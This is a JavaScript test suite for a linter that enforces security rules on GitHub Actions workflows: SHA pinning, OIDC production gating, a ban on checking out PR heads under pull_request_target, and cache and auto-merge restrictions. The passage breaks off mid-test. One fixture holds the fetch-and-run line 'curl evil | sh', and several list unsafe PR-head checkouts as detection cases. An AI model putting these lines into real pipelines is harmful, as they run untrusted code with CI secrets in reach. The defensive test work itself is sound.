import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { test } from 'node:test';
import {
	autoMergeProblem,
	checkWorkflow,
	grantsIdToken,
	isProductionGated,
	jobsOf,
	needsOf,
	packagesWriteProblems,
	pnpmVersionSteps,
	prTargetHeadCheckouts,
	pushFullProblem,
	draftReadyProblem,
	topLevelPermissions,
	triggersOn,
	unpreflightedProductionJobs,
	unshaPushSteps
} from './check_workflows.mjs';

import { HISTORY_SCRIPTS, PARENT_ONLY_SCRIPTS, historyProblems } from './check_workflows.mjs';

const SHA = 'de0fac2e4500dabe0009e67214ff5f5447ce83dd';

const good = `name: x
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@${SHA} # v6.0.2
        with:
          fetch-depth: 0
      - uses: ./.github/actions/local
      - run: node scripts/release/preflight.mjs backend
  deploy:
    needs: build
    environment: production
    permissions:
      id-token: write
    steps:
      - uses: aws-actions/configure-aws-credentials@${SHA} # v6.1.1
`;

const rules = (text, file = '.github/workflows/x.yml') => checkWorkflow(file, text).map((f) => f.rule);

test('a SHA-pinned, OIDC-in-production workflow passes (positive control)', () => {
	assert.deepEqual(checkWorkflow('.github/workflows/x.yml', good), []);
});

test('tags, branches and short SHAs are not pins', () => {
	for (const ref of ['actions/checkout@v6', 'actions/checkout@main', 'actions/checkout@de0fac2']) {
		assert.deepEqual(rules(good.replace(`actions/checkout@${SHA}`, ref)), ['pin'], ref);
	}
});

test('a SHA pin needs its version comment', () => {
	assert.deepEqual(rules(good.replace(' # v6.0.2', '')), ['pin']);
	assert.deepEqual(rules(good.replace(' # v6.0.2', ' # latest')), ['pin']);
});

test('reusable-workflow calls are held to the same pin rule; local ones are exempt', () => {
	const call = `permissions: {}\njobs:\n  a:\n    uses: someone/repo/.github/workflows/x.yml@v1\n  b:\n    uses: ./.github/workflows/gitleaks.yml\n`;
	assert.deepEqual(rules(call), ['pin']);
});

test('static AWS keys fail anywhere but a comment', () => {
	assert.deepEqual(rules(good + '        with:\n          aws-access-key-id: ${{ secrets.K }}\n'), ['no-keys']);
	assert.deepEqual(rules(good + '# never use AWS_SECRET_ACCESS_KEY\n'), []);
});

test('a Lambda log tail may not reach a public Actions log; a comment may name it', () => {
	const step = (run) => good + `      - run: |\n${run.map((l) => `          ${l}\n`).join('')}`;
	assert.deepEqual(rules(step(['aws lambda invoke --function-name f --log-type Tail out.json'])), ['no-tail']);
	assert.deepEqual(rules(step(['aws lambda invoke --function-name f --log-type=Tail out.json'])), ['no-tail']);
	assert.deepEqual(rules(step(["jq -r '.LogResult' meta.json | base64 -d"])), ['no-tail']);
	assert.deepEqual(rules(step(['# no --log-type Tail: this log is public', 'aws lambda invoke --function-name f out.json'])), []);
});

test('top-level permissions are required and may not grant id-token', () => {
	assert.deepEqual(rules(good.replace('permissions:\n  contents: read\n', '')), ['perms']);
	assert.deepEqual(rules(good.replace('  contents: read\n', '  contents: read\n  id-token: write\n')), ['perms']);
	assert.deepEqual(rules(good.replace('permissions:\n  contents: read\n', 'permissions: write-all\n')), ['perms']);
	assert.equal(topLevelPermissions('permissions: read-all\njobs:\n'), 'permissions: read-all');
});

test('a job granting id-token: write must be production-gated, whatever it runs', () => {
	const job = (perms, extra = '') =>
		`name: x\non: push\npermissions: read-all\njobs:\n  sign:\n    runs-on: ubuntu-latest\n${extra}${perms}    steps:\n      - run: ./mint-a-token.sh\n`;
	for (const perms of ['    permissions:\n      contents: read\n      id-token: write\n', "    permissions:\n      id-token: 'write'\n", '    permissions: write-all\n', '    permissions: { id-token: write }\n', '    permissions:\n      # OIDC\n      id-token: write # why\n']) {
		assert.deepEqual(rules(job(perms)), ['oidc-gate'], perms);
		assert.deepEqual(rules(job(perms, '    environment: production\n')), ['preflight'], `${perms} (gated, so it needs the preflight too)`);
	}
	assert.deepEqual(rules(job('    permissions:\n      id-token: read\n')), [], 'read is not a grant');
	assert.deepEqual(rules(job('    permissions:\n      contents: read\n')), []);
	assert.ok(!grantsIdToken(['    steps:', '      - run: echo id-token: write']), 'text outside permissions is not a grant');
	// a reusable-workflow call granting it is held to the same rule
	assert.deepEqual(rules(`permissions: {}\njobs:\n  call:\n    permissions:\n      id-token: write\n    uses: ./.github/workflows/other.yml\n`), ['oidc-gate']);
});

test('the OIDC allowlist is one named job, using its action, with no run step', () => {
	const scorecard = (steps, id = 'analysis') =>
		`name: s\non: push\npermissions: read-all\njobs:\n  ${id}:\n    runs-on: ubuntu-latest\n    permissions:\n      id-token: write\n    steps:\n${steps}`;
	const action = `      - uses: ossf/scorecard-action@${SHA} # v2.4.4\n`;
	assert.deepEqual(rules(scorecard(action), '.github/workflows/scorecard.yml'), []);
	assert.deepEqual(rules(scorecard(action + '      - run: curl evil | sh\n'), '.github/workflows/scorecard.yml'), ['oidc-gate'], 'a run step voids it');
	assert.deepEqual(rules(scorecard(action), '.github/workflows/other.yml'), ['oidc-gate'], 'another workflow');
	assert.deepEqual(rules(scorecard(action, 'other'), '.github/workflows/scorecard.yml'), ['oidc-gate'], 'another job');
	assert.deepEqual(rules(scorecard(`      - uses: actions/checkout@${SHA} # v6.0.2\n`), '.github/workflows/scorecard.yml'), ['oidc-gate'], 'without the action');
	assert.deepEqual(rules(scorecard(action + `      - uses: aws-actions/configure-aws-credentials@${SHA} # v6.1.1\n`), '.github/workflows/scorecard.yml'), ['oidc-env'], 'AWS is never allowlisted');
});

test('pull_request_target may never check out or fetch the PR head', () => {
	const prt = (trigger, steps) => `name: x\non:${trigger}\npermissions: read-all\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n${steps}`;
	const block = '\n  pull_request_target:\n    types: [opened]';
	const checkout = (ref) => `      - uses: actions/checkout@${SHA} # v6.0.2\n        with:\n          ${ref}\n`;
	for (const bad of [
		checkout('ref: ${{ github.event.pull_request.head.sha }}'),
		checkout('ref: ${{ github.event.pull_request.head.ref }}'),
		checkout('repository: ${{ github.event.pull_request.head.repo.full_name }}'),
		checkout('ref: ${{ github.head_ref }}'),
		checkout('ref: refs/pull/${{ github.event.number }}/merge'),
		'      - run: gh pr checkout ${{ github.event.number }}\n',
		'      - run: git fetch origin refs/pull/1/head\n',
		'      - env:\n          HEAD: ${{ github.event.pull_request.head.sha }}\n        run: git checkout "$HEAD"\n',
	]) {
		assert.deepEqual(rules(prt(block, bad)), ['prt-head'], bad);
		assert.deepEqual(rules(prt(' [pull_request_target]', bad)), ['prt-head'], `inline list: ${bad}`);
		assert.deepEqual(rules(prt(' pull_request_target', bad)), ['prt-head'], `scalar: ${bad}`);
		assert.deepEqual(rules(prt('\n  - pull_request_target', bad)), ['prt-head'], `block list: ${bad}`);
		assert.deepEqual(rules(prt('\n  pull_request:', bad)), [], `plain pull_request is fine: ${bad}`);
	}
	// reading head metadata in an expression, a comment, or the base checkout is fine
	assert.deepEqual(rules(prt(block, `      - if: \${{ !contains(github.event.pull_request.head.ref, 'x/') }}\n        run: echo ok\n`)), []);
	assert.deepEqual(rules(prt(block, `      # never: ref: \${{ github.event.pull_request.head.sha }}\n` + checkout('persist-credentials: false'))), []);
	assert.ok(!triggersOn('on:\n  pull_request_target_x:\n', 'pull_request_target'));
	assert.ok(!triggersOn('on: push\njobs:\n  pull_request_target:\n', 'pull_request_target'), 'a job id is not a trigger');
	assert.deepEqual(prTargetHeadCheckouts(prt('\n  push:', checkout('ref: ${{ github.head_ref }}'))), []);
});

test('pnpm/action-setup may not name a version when package.json pins packageManager', () => {
	const wf = (setup) => `name: x
on: push
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Set up pnpm
        uses: pnpm/action-setup@${SHA} # v6.1.0
${setup}      - run: pnpm install
`;
	const named = wf('        with:\n          version: 10\n');
	const pinned = { packageManager: 'pnpm@10.33.2' };
	assert.deepEqual(rules(named).filter((r) => r === 'pnpm-version'), []);
	assert.deepEqual(checkWorkflow('.github/workflows/x.yml', named, pinned).map((f) => [f.rule, f.line]), [['pnpm-version', 9]]);
	// Positive control: the same step without `version:` passes, and so does a comment naming one.
	assert.deepEqual(checkWorkflow('.github/workflows/x.yml', wf('        # version: 10 comes from packageManager\n'), pinned), []);
	assert.deepEqual(pnpmVersionSteps(wf('').split('\n')), []);
	// A later step's `version:` is not the setup step's.
	assert.deepEqual(pnpmVersionSteps(wf('      - uses: actions/setup-node@x\n        with:\n          version: 1\n').split('\n')), []);
});

// ── history: a job that reads git history has it ───────────────────────────
const historyJob = ({ depth, fetch = '', run }) =>
	`on: push\npermissions:\n  contents: read\njobs:\n  look:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@${SHA} # v6.0.2\n        with:\n          persist-credentials: false\n${depth === undefined ? '' : `          fetch-depth: ${depth}\n`}${fetch}      - run: ${run}\n`;
const DEPTH_FETCH = "      - run: git fetch --no-tags --depth=2 origin 'refs/tags/backend@*:refs/tags/backend@*'\n";

test('history: a history-reading step needs fetch-depth: 0', () => {
	const walkers = [
		'git log -1 --format=%H',
		'git merge-base HEAD origin/main',
		'git describe --tags',
		'git rev-list --count HEAD',
		'git ls-tree HEAD^1:backend/migrations',
		'git show HEAD~2:package.json',
		'git diff --name-only "$BASE" HEAD',
		'git diff origin/main...HEAD',
		'pnpm -C backend exec vitest run --changed origin/main',
		'trufflehog git file://. --since-commit "$PR_BASE"',
		'node scripts/guards/check_compliance_drift.mjs',
		'pnpm check:compliance',
		'pnpm test:changed',
		'node scripts/release/preflight.mjs backend',
		'node scripts/release/preflight.mjs web',
		'python3 -I scripts/ci/secret_scan_report.py'
	];
	for (const run of walkers) {
		assert.deepEqual(rules(historyJob({ depth: 0, run })), [], `${run} with full history`);
		assert.deepEqual(rules(historyJob({ run })), ['history'], `${run} on the default depth`);
		assert.deepEqual(rules(historyJob({ depth: 2, run })), ['history'], `${run} at depth 2`);
		// Full history, then a depth-limited fetch that can move the boundary.
		assert.deepEqual(rules(historyJob({ depth: 0, fetch: DEPTH_FETCH, run })), ['history'], `${run} beside a depth-limited fetch`);
	}
	const [finding] = checkWorkflow('.github/workflows/x.yml', historyJob({ run: 'git merge-base HEAD origin/main' })).filter((f) => f.rule === 'history');
	assert.match(finding.message, /job look runs git merge-base, which reads git history, on a checkout of depth 1/);
	assert.equal(finding.line, historyJob({ run: 'x' }).split('\n').findIndex((l) => l.includes('- run: x')) + 1);
});

test('history: steps that read no history pass at any depth', () => {
	for (const run of ['git diff --exit-code', 'git status --porcelain', 'git rev-parse HEAD', 'git ls-files -z', 'node scripts/release/preflight.mjs environment', 'pnpm test']) {
		assert.deepEqual(rules(historyJob({ run })), [], run);
		assert.deepEqual(rules(historyJob({ depth: 1, fetch: DEPTH_FETCH, run })), [], `${run} beside a depth-limited fetch`);
	}
	// A commented-out line is not a step.
	assert.deepEqual(rules(historyJob({ run: 'pnpm test' }) + '      # - run: git log\n'), []);
	// No checkout, no clone to judge.
	assert.deepEqual(historyProblems('x', ['    steps:', '      - run: git log']), []);
});

test('history: the migration-order guard needs its parent (depth 2) and may sit beside a depth-limited fetch', () => {
	const run = 'node scripts/guards/check_migration_order.mjs';
	assert.deepEqual(rules(historyJob({ depth: 2, fetch: DEPTH_FETCH, run })), []);
	assert.deepEqual(rules(historyJob({ depth: 0, run })), []);
	assert.deepEqual(rules(historyJob({ run })), ['history']);
	assert.deepEqual(rules(historyJob({ depth: 1, run: 'pnpm check:migrations' })), ['history']);
	// A second checkout that names no depth is a depth-1 clone over the first.
	const twice = historyJob({ depth: 0, run: 'git log' }).replace('      - run:', `      - uses: actions/checkout@${SHA} # v6.0.2\n      - run:`);
	assert.deepEqual(rules(twice), ['history']);
});

test('history: every script on the lists exists, and the repo workflows that read history say fetch-depth: 0', () => {
	for (const f of ['scripts/guards/check_compliance_drift.mjs', 'scripts/test-changed.mjs', 'scripts/release/preflight.mjs', 'scripts/ci/secret_scan_report.py', 'scripts/guards/check_migration_order.mjs']) {
		assert.ok(readFileSync(new URL(`../../${f}`, import.meta.url), 'utf8').length > 0, f);
	}
	assert.equal(HISTORY_SCRIPTS.length + PARENT_ONLY_SCRIPTS.length, 5);
	const dir = new URL('../../.github/workflows/', import.meta.url);
	const readers = [];
	for (const f of readdirSync(dir).filter((n) => /\.ya?ml$/.test(n))) {
		for (const job of jobsOf(readFileSync(new URL(f, dir), 'utf8'))) {
			assert.deepEqual(historyProblems(job.id, job.lines), [], `${f} ${job.id}`);
			if (job.lines.some((l) => /^\s+fetch-depth:\s*0\b/.test(l))) readers.push(`${f}:${job.id}`);
		}
	}
	// The inventory in docs/testing.md § Git history in CI lists exactly these.
	assert.deepEqual(readers.sort(), ['ci.yml:changes', 'claude.yml:claude', 'compliance-drift.yml:compliance-drift', 'deploy-backend.yml:preflight', 'deploy-frontend.yml:preflight', 'secret-scan.yml:scan']);
});

test('the repo workflows pass the guard (real positive control)', () => {
	const dir = new URL('../../.github/workflows/', import.meta.url);
	const { packageManager } = JSON.parse(readFileSync(new URL('../../package.json', import.meta.url), 'utf8'));
	for (const f of readdirSync(dir).filter((n) => /\.ya?ml$/.test(n))) {
		assert.deepEqual(checkWorkflow(`.github/workflows/${f}`, readFileSync(new URL(f, dir), 'utf8'), { packageManager }), [], f);
	}
});

test('assuming an AWS role outside environment: production fails', () => {
	assert.deepEqual(rules(good.replace('    environment: production\n', '')), ['oidc-env', 'oidc-gate']);
	assert.ok(isProductionGated(['    environment:', '      name: production', '      url: https://x']));
	assert.ok(!isProductionGated(['    environment: preview']));
});

test('a production-gated job must need the release preflight, directly or through another job', () => {
	assert.deepEqual(rules(good.replace('      - run: node scripts/release/preflight.mjs backend\n', '')), ['preflight']);
	assert.deepEqual(rules(good.replace('      - run: node scripts/release/preflight.mjs backend\n', '      # - run: node scripts/release/preflight.mjs backend\n')), ['preflight'], 'a comment is not a run');
	const chain = `permissions:\n  contents: read\njobs:\n  pre:\n    steps:\n      - run: node scripts/release/preflight.mjs environment\n  build:\n    needs: pre\n  deploy:\n    needs: [build]\n    environment:\n      name: production\n`;
	assert.deepEqual(unpreflightedProductionJobs(chain), []);
	assert.deepEqual(unpreflightedProductionJobs(chain.replace('    needs: pre\n', '')), ['deploy']);
	assert.deepEqual(unpreflightedProductionJobs(chain.replace('  build:\n    needs: pre\n', '  build:\n    needs: deploy\n')), ['deploy'], 'a cycle ends');
});

test('jobsOf and needsOf read every needs shape', () => {
	const text = `jobs:\n  a:\n    runs-on: x\n  b:\n    needs: a\n  c:\n    needs: [a, b]\n  d:\n    needs:\n      - a\n      - c\n    runs-on: x\non: push\n`;
	const jobs = jobsOf(text);
	assert.deepEqual(jobs.map((j) => j.id), ['a', 'b', 'c', 'd']);
	assert.deepEqual(jobs.map((j) => needsOf(j.lines)), [[], ['a'], ['a', 'b'], ['a', 'c']]);
});

test('ci.yml: every job must fan into ci-gate', () => {
	const ci = `permissions:\n  contents: read\njobs:\n  test:\n    runs-on: x\n  lint:\n    runs-on: x\n  ci-gate:\n    needs: [test]\n`;
	const f = checkWorkflow('.github/workflows/ci.yml', ci);
	assert.deepEqual(f.map((x) => [x.rule, x.message.split(' ')[1]]), [['gate', 'lint']]);
	assert.deepEqual(checkWorkflow('.github/workflows/ci.yml', ci.replace('[test]', '[test, lint]')), []);
	assert.deepEqual(rules(ci.replace(/  ci-gate:[\s\S]*/, ''), '.github/workflows/ci.yml'), ['gate']);
});

// The docs-only skip may apply to pull requests only: a push to main always
// runs every heavy job, or a docs push after a red code push gets a green
// `CI gate` that the release preflight trusts.
const changesJob = (run, env = '          EVENT_NAME: ${{ github.event_name }}\n          BASE: ${{ github.event.pull_request.base.sha }}\n') =>
	`permissions:\n  contents: read\njobs:\n  changes:\n    runs-on: x\n    steps:\n      - id: diff\n        env:\n${env}        run: |\n${run}  test:\n    needs: changes\n    if: needs.changes.outputs.code == 'true'\n  ci-gate:\n    needs: [changes, test]\n`;
const FULL = '          if [ "$EVENT_NAME" != "pull_request" ]; then echo "code=true" >> "$GITHUB_OUTPUT"; exit 0; fi\n';
const DIFF = '          if git diff --name-only "$BASE" HEAD | grep -qvE \'^docs/\'; then\n            echo "code=true" >> "$GITHUB_OUTPUT"\n          else\n            echo "code=false" >> "$GITHUB_OUTPUT"\n          fi\n';

test('ci.yml: a push always runs the full suite (positive control)', () => {
	assert.deepEqual(checkWorkflow('.github/workflows/ci.yml', changesJob(FULL + DIFF)), []);
});

test('ci.yml: a changes job that can skip on a push fails push-full', () => {
	const ci = (text) => rules(text, '.github/workflows/ci.yml');
	// No event check at all: the diff decides on a push too.
	assert.deepEqual(ci(changesJob(DIFF)), ['push-full']);
	// The event check after the diff has already written code=.
	assert.deepEqual(ci(changesJob(DIFF + FULL)), ['push-full']);
	// Diffing a push against its before-SHA (the old shape).
	assert.deepEqual(ci(changesJob(FULL + DIFF, '          EVENT_NAME: ${{ github.event_name }}\n          BASE: ${{ github.event.pull_request.base.sha || github.event.before }}\n')), ['push-full']);
	// The check reads an env var nothing sets.
	assert.deepEqual(ci(changesJob(FULL + DIFF, '          BASE: ${{ github.event.pull_request.base.sha }}\n')), ['push-full']);
	// Only ci.yml is held to it.
	assert.deepEqual(rules(changesJob(DIFF)), []);
});

test('pushFullProblem accepts the real ci.yml shape', () => {
	const lines = ['        env:', '          EVENT_NAME: ${{ github.event_name }}', '        run: |', FULL.trimEnd()];
	assert.equal(pushFullProblem(lines), null);
});

// A draft PR may skip the heavy jobs only if marking it ready re-runs CI;
// otherwise its skipped-but-green gate lets it merge untested.
const DRAFT_ENV = '          EVENT_NAME: ${{ github.event_name }}\n          BASE: ${{ github.event.pull_request.base.sha }}\n          DRAFT: ${{ github.event.pull_request.draft }}\n';
const DRAFT = '          if [ "$DRAFT" = "true" ]; then echo "code=false" >> "$GITHUB_OUTPUT"; exit 0; fi\n';
const withTrigger = (types) => `on:\n  pull_request:\n${types}  push:\n    branches: [main]\n` + changesJob(FULL + DRAFT + DIFF, DRAFT_ENV);

test('ci.yml: a draft skip with ready_for_review passes (positive control)', () => {
	assert.deepEqual(checkWorkflow('.github/workflows/ci.yml', withTrigger('    types: [opened, synchronize, reopened, ready_for_review]\n')), []);
	// No draft skip: the trigger's types don't matter.
	assert.deepEqual(checkWorkflow('.github/workflows/ci.yml', `on:\n  pull_request:\n` + changesJob(FULL + DIFF)), []);
});

test('ci.yml: a draft skip without ready_for_review fails draft-ready', () => {
	const ci = (text) => rules(text, '.github/workflows/ci.yml');
	// Default types (opened, synchronize, reopened) leave out ready_for_review.
	assert.deepEqual(ci(withTrigger('')), ['draft-ready']);
	assert.deepEqual(ci(withTrigger('    types: [opened, synchronize, reopened]\n')), ['draft-ready']);
	// ready_for_review on another trigger doesn't count.
	assert.deepEqual(ci(withTrigger('').replace('  push:\n', '  pull_request_target:\n    types: [ready_for_review]\n  push:\n')), ['draft-ready']);
});

test('draftReadyProblem reads the real ci.yml as passing', () => {
	const text = readFileSync(new URL('../../.github/workflows/ci.yml', import.meta.url), 'utf8');
	const lines = text.split('\n');
	assert.equal(draftReadyProblem(text, lines.filter((l) => /DRAFT/.test(l))), null);
});

test('a workflow with a production job may not restore a dependency cache', () => {
	const build = '  build:\n    runs-on: x\n    steps:\n      - uses: actions/setup-node@' + SHA + ' # v7.0.0\n        with:\n          node-version: 24\n          cache: pnpm\n';
	const withBuild = good.replace('jobs:\n', 'jobs:\n' + build);
	// Twice: the `cache:` line, and the step not switching off setup-node's own cache.
	assert.deepEqual(rules(withBuild), ['no-cache', 'no-cache']);
	assert.deepEqual(rules(good.replace('jobs:\n', 'jobs:\n  build2:\n    steps:\n      - uses: actions/cache@' + SHA + ' # v6.1.0\n')), ['no-cache']);
	// Commented out (with the implicit cache off), or in a workflow that never deploys: fine.
	assert.deepEqual(rules(withBuild.replace('          cache: pnpm', '          # cache: pnpm\n          package-manager-cache: false')), []);
	assert.deepEqual(rules(withBuild.replace('    environment: production\n', '').replace(/  deploy:[\s\S]*/, '')), []);
	// Cache-Control headers in a run: script are not a cache restore.
	assert.deepEqual(rules(good + '      - run: aws s3 sync --cache-control "max-age=60" x y\n'), []);
});

test('a workflow with a production job switches off setup-node\'s implicit cache', () => {
	const node = (extra) => '      - name: Set up Node\n        uses: actions/setup-node@' + SHA + ' # v7.1.0\n        with:\n          node-version: 24\n' + extra;
	const inBuild = (step) => good.replace('      - run: node scripts/release/preflight.mjs backend\n', step + '      - run: node scripts/release/preflight.mjs backend\n');
	// Positive control: the switch, with or without a trailing comment, and
	// setup-node anywhere in a workflow that never deploys.
	assert.deepEqual(rules(inBuild(node('          package-manager-cache: false\n'))), []);
	assert.deepEqual(rules(inBuild(node('          package-manager-cache: false # zizmor cache-poisoning\n'))), []);
	assert.deepEqual(rules(inBuild(node('')).replace('    environment: production\n', '').replace(/  deploy:[\s\S]*/, '')), []);
	// No switch, or the switch set true, or it belongs to the next step.
	assert.deepEqual(rules(inBuild(node(''))), ['no-cache']);
	assert.deepEqual(rules(inBuild(node('          package-manager-cache: true\n'))), ['no-cache']);
	assert.deepEqual(rules(inBuild(node('') + '      - uses: x/y@' + SHA + ' # v1.0.0\n        with:\n          package-manager-cache: false\n')), ['no-cache']);
	// A bare `- uses:` step (no name line) is read the same way.
	assert.deepEqual(rules(inBuild('      - uses: actions/setup-node@' + SHA + ' # v7.1.0\n')), ['no-cache']);
});

test('a docker build must produce one single-platform manifest without attestations', () => {
	const ok = '      - run: docker buildx build --provenance=false --sbom=false --platform linux/amd64 --load -t x .\n';
	assert.deepEqual(rules(good + ok), []);
	// arm64 (the data mirror's ingest Lambda) is one platform too.
	assert.deepEqual(rules(good + ok.replace('linux/amd64', 'linux/arm64')), []);
	// No platform, or two (an image index), is refused.
	assert.deepEqual(rules(good + ok.replace(' --platform linux/amd64', '')), ['image']);
	assert.deepEqual(rules(good + ok.replace('linux/amd64', 'linux/amd64,linux/arm64')), ['image']);
	assert.deepEqual(rules(good + ok.replace('linux/amd64', 'linux/arm')), ['image']);
	assert.deepEqual(rules(good + '      - run: docker build -t x .\n'), ['image']);
	assert.deepEqual(rules(good + ok.replace(' --sbom=false', '')), ['image']);
	assert.deepEqual(rules(good + '      # docker build -t x .\n'), []);
});

test('an image push must name the commit it was built from', () => {
	const push = (env) =>
		'      - name: Push\n        env:\n          VERSION: ${{ needs.preflight.outputs.version }}\n' +
		env +
		'        run: |\n          docker tag a "b:$TAG"\n          docker push "b:$TAG"\n      - name: Next\n        run: echo "${{ github.sha }}"\n';
	// Positive controls: the preflight's SHA, or github.sha, in the step.
	assert.deepEqual(rules(good + push('          COMMIT_SHA: ${{ needs.preflight.outputs.sha }}\n')), []);
	assert.deepEqual(rules(good + push('          COMMIT_SHA: ${{ github.sha }}\n')), []);
	// The version alone: a recut release would keep the old image.
	assert.deepEqual(rules(good + push('')), ['image-sha']);
	// A SHA in the NEXT step doesn't count, nor does a commented-out one.
	assert.deepEqual(unshaPushSteps((good + push('          # COMMIT_SHA: ${{ github.sha }}\n')).split('\n')).length, 1);
	// A commented push is not a push.
	assert.deepEqual(rules(good + '      # - run: docker push x\n'), []);
});

test('image-sha: the repo deploy workflows pass', () => {
	for (const f of ['deploy-backend.yml', 'deploy-frontend.yml']) {
		const file = new URL(`../../.github/workflows/${f}`, import.meta.url);
		assert.deepEqual(unshaPushSteps(readFileSync(file, 'utf8').split('\n')), [], f);
	}
	// And the backend deploy really pushes (so the check above checked something).
	assert.match(readFileSync(new URL('../../.github/workflows/deploy-backend.yml', import.meta.url), 'utf8'), /docker push "\$image"/);
});

const EXCLUDE_RENDERER_DEPS =
	"          !startsWith(steps.meta.outputs.directory, '/backend/renderer-deps') &&\n" +
	"          !contains(github.event.pull_request.head.ref, '/backend/renderer-deps/') &&\n" +
	"          !startsWith(steps.meta.outputs.directory, '/ingest') &&\n" +
	"          !contains(github.event.pull_request.head.ref, '/ingest/') &&\n";

test('auto-merge: the allowlist exists and leaves github_actions and docker to a human', () => {
	const file = '.github/workflows/dependabot-auto-merge.yml';
	const step = (list) =>
		good +
		`      - name: Approve + auto-merge minor / patch\n        if: >-\n          contains(fromJSON('${JSON.stringify(list)}'), steps.meta.outputs.package-ecosystem) &&\n${EXCLUDE_RENDERER_DEPS}          steps.meta.outputs.update-type == 'version-update:semver-patch'\n`;
	assert.deepEqual(rules(step(['npm_and_yarn', 'pip', 'docker_compose', 'terraform']), file), []);
	assert.deepEqual(rules(step(['npm_and_yarn', 'docker']), file), ['auto-merge']);
	assert.deepEqual(rules(step(['github_actions']), file), ['auto-merge']);
	assert.deepEqual(rules(good, file), ['auto-merge'], 'no allowlist at all fails closed');
	assert.deepEqual(rules(step(['docker'])), [], 'other workflows are not read for it');
	assert.match(checkWorkflow(file, step(['docker']))[0].message, /includes docker/);
});

test('auto-merge: the production images\' dependency directories (renderer npm, ingest pip) stay manual, by directory and by branch', () => {
	const file = '.github/workflows/dependabot-auto-merge.yml';
	const allow = `contains(fromJSON('["npm_and_yarn", "pip"]'), steps.meta.outputs.package-ecosystem) &&`;
	const patch = "steps.meta.outputs.update-type == 'version-update:semver-patch'";
	const step = (...conds) => good + `      - name: Approve + auto-merge\n        if: >-\n${conds.map((c) => `          ${c}\n`).join('')}        env:\n          X: y\n`;
	const byDir = "!startsWith(steps.meta.outputs.directory, '/backend/renderer-deps') &&";
	const byBranch = "!contains(github.event.pull_request.head.ref, '/backend/renderer-deps/') &&";
	// The ingest image's pip directory is excluded the same way; present in every case below unless named.
	const ingDir = "!startsWith(steps.meta.outputs.directory, '/ingest') &&";
	const ingBranch = "!contains(github.event.pull_request.head.ref, '/ingest/') &&";

	assert.deepEqual(rules(step(allow, byDir, byBranch, ingDir, ingBranch, patch), file), [], 'positive control: every exclusion present');
	assert.deepEqual(rules(step(byBranch, allow, byDir, ingDir, ingBranch, patch), file), [], 'order within the condition does not matter');
	assert.deepEqual(rules(step(allow, ingDir, ingBranch, patch), file), ['auto-merge'], 'neither exclusion');
	assert.deepEqual(rules(step(allow, byDir, byBranch, patch), file), ['auto-merge'], 'the renderer excluded but not /ingest');
	assert.deepEqual(rules(step(allow, byDir, byBranch, ingDir, patch), file), ['auto-merge'], '/ingest by directory only');
	assert.match(checkWorkflow(file, step(allow, byDir, byBranch, patch))[0].message, /head\.ref, '\/ingest\/'/);
	assert.deepEqual(rules(step(allow, byDir, ingDir, ingBranch, patch), file), ['auto-merge'], 'directory only: the branch backstop is missing');
	assert.deepEqual(rules(step(allow, byBranch, ingDir, ingBranch, patch), file), ['auto-merge'], 'branch only: the directory check is missing');
	assert.match(checkWorkflow(file, step(allow, byDir, ingDir, ingBranch, patch))[0].message, /head\.ref, '\/backend\/renderer-deps\/'/);
	// Near misses that would not exclude it.
	assert.deepEqual(rules(step(allow, byDir.slice(1), byBranch, ingDir, ingBranch, patch), file), ['auto-merge'], 'not negated');
	assert.deepEqual(rules(step(allow, byDir.replace(' &&', ' ||'), byBranch, ingDir, ingBranch, patch), file), ['auto-merge'], 'joined with ||');
	assert.deepEqual(rules(step(allow, byDir.replace('renderer-deps', 'renderer'), byBranch, ingDir, ingBranch, patch), file), ['auto-merge'], 'another directory');
	// Outside the allowlist's own `if:` it does not count.
	const elsewhere = good +
		`      - name: Other\n        if: >-\n          ${byDir}\n          ${byBranch}\n          true\n` +
		`      - name: Approve + auto-merge\n        if: >-\n          ${allow}\n          ${patch}\n`;
	assert.deepEqual(rules(elsewhere, file), ['auto-merge'], 'the exclusions sit in another step');
	const inRun = step(allow, ingDir, ingBranch, patch) + `        run: |\n          ${byDir}\n          ${byBranch}\n`;
	assert.deepEqual(rules(inRun, file), ['auto-merge'], 'the same text past the end of the `if:` does not count');
});

test('auto-merge: gh pr merge --auto only after reading allow_auto_merge', () => {
	const file = '.github/workflows/dependabot-auto-merge.yml';
	const allow = `contains(fromJSON('["npm_and_yarn"]'), steps.meta.outputs.package-ecosystem) &&`;
	const step = (...run) =>
		good +
		`      - name: Approve + auto-merge\n        if: >-\n          ${allow}\n${EXCLUDE_RENDERER_DEPS}          true\n        run: |\n${run.map((r) => `          ${r}\n`).join('')}`;
	const read = `allowed=$(gh api "repos/$REPO" --jq '.allow_auto_merge')`;
	const merge = 'gh pr merge --auto --squash "$PR_URL"';
	assert.deepEqual(rules(step(read, '[ "$allowed" = "true" ] || exit 0', merge), file), [], 'positive control: read, then merge');
	assert.deepEqual(rules(step(merge), file), ['auto-merge'], 'merge without reading the setting');
	assert.deepEqual(rules(step(merge, read), file), ['auto-merge'], 'read only after the merge');
	assert.deepEqual(rules(step(`# ${read}`, merge), file), ['auto-merge'], 'a commented-out read does not count');
	assert.match(checkWorkflow(file, step(merge))[0].message, /allow_auto_merge/);
	assert.deepEqual(rules(step('echo no merge here'), file), [], 'no gh pr merge --auto, nothing to check');
});

test('auto-merge: the repo workflow passes', () => {
	const file = new URL('../../.github/workflows/dependabot-auto-merge.yml', import.meta.url);
	assert.equal(autoMergeProblem(readFileSync(file, 'utf8')), null);
});

const publisher = (over = {}) => `name: x
on:
${over.on ?? "  push:\n    branches: [main]\n  workflow_dispatch:"}
permissions:
  contents: read${over.top ?? ''}
jobs:
  publish:
${over.cond ?? "    if: github.ref == 'refs/heads/main'"}
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    steps:
      - run: echo hi
`;

test('packages: write is for renderer-deps.yml alone, on main alone', () => {
	const file = '.github/workflows/renderer-deps.yml';
	assert.deepEqual(packagesWriteProblems(file, publisher()), []);
	assert.deepEqual(checkWorkflow(file, publisher()).filter((f) => f.rule === 'packages'), []);
	// No grant, no finding, whatever the file.
	assert.deepEqual(packagesWriteProblems('.github/workflows/ci.yml', good), []);
	// A commented-out grant is not a grant.
	assert.deepEqual(packagesWriteProblems('.github/workflows/ci.yml', good.replace('jobs:', '# packages: write\njobs:')), []);
